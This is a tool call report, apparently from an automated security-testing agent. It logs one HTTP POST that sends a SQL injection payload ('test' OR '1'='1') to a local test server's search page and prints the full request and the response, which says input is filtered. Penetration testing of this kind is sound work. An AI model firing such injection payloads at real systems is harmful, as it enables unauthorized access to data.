# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EcK03QiCZ1jDhhpFGcqqL7Vfgn

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=test' OR '1'='1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (283 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 34
Content-Type: application/x-www-form-urlencoded

username=test%27+OR+%271%27%3D%271
[info] remote 127.0.0.1:8080 is open
[info] dns: 144ns, connect: 601.686µs, server: 3.499925ms, total: 5.016932ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:283] saved to /home/djx/yakit-projects/temp/http-request-3686190727.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-618202549.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:36:30 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
